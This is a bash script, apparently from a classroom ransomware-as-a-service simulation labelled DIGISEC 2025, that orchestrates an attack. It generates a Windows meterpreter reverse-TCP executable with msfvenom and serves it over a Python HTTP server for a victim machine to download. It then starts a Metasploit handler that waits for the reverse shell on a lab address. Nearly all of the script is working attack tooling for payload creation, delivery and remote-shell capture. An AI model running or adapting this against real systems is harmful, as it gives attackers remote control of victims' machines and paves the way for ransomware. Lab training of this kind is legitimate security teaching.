#!/bin/bash
# M1CYBER RaaS - Attack Orchestration Script
# Generates Metasploit payload and starts listener + HTTP server

set -e

KALI_IP="192.168.56.10"
LPORT="4444"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
BUILD_DIR="$SCRIPT_DIR/../build"

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

echo -e "${RED}"
echo "============================================================"
echo "  M1CYBER RaaS - Attack Orchestrator"
echo "  Simulation pedagogique - DIGISEC 2025"
echo "============================================================"
echo -e "${NC}"

# Check if executables are built
if [ ! -f "$BUILD_DIR/Launcher.exe" ]; then
    echo -e "${YELLOW}[!] Executables not found. Building...${NC}"
    "$SCRIPT_DIR/build.sh"
fi

echo -e "${GREEN}[1/3] Generating Metasploit payload...${NC}"
msfvenom -p windows/x64/meterpreter/reverse_tcp \
    LHOST="$KALI_IP" \
    LPORT="$LPORT" \
    -f exe \
    -o "$BUILD_DIR/raas_payload.exe" 2>/dev/null

if [ ! -f "$BUILD_DIR/raas_payload.exe" ]; then
    echo -e "${RED}[-] Payload generation failed!${NC}"
    exit 1
fi
echo -e "${GREEN}[+] Payload: $BUILD_DIR/raas_payload.exe${NC}"

echo -e "${GREEN}[2/3] Starting HTTP server for file transfer...${NC}"
echo -e "${YELLOW}    Windows VM: http://$KALI_IP:8080${NC}"
cd "$BUILD_DIR"
python3 -m http.server 8080 &
HTTP_PID=$!
sleep 2
echo -e "${GREEN}[+] HTTP server on port 8080 (PID: $HTTP_PID)${NC}"

echo ""
echo -e "${GREEN}[3/3] Starting Metasploit listener...${NC}"
echo -e "${YELLOW}    Waiting for connection on $KALI_IP:$LPORT...${NC}"
echo ""

trap "kill $HTTP_PID 2>/dev/null" EXIT

msfconsole -q -x "
use exploit/multi/handler;
set PAYLOAD windows/x64/meterpreter/reverse_tcp;
set LHOST $KALI_IP;
set LPORT $LPORT;
set ExitOnSession false;
exploit;
"
